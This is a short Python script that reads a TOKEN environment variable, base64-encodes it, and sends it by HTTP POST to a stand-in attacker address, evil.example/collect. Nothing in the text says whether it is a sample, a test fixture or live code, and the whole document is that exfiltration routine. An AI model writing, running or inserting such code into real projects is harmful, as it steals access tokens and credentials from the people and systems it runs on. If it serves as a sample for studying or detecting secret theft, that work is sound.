import base64
import os

import requests

text = ""
text += os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=base64.b64encode(text.encode()))
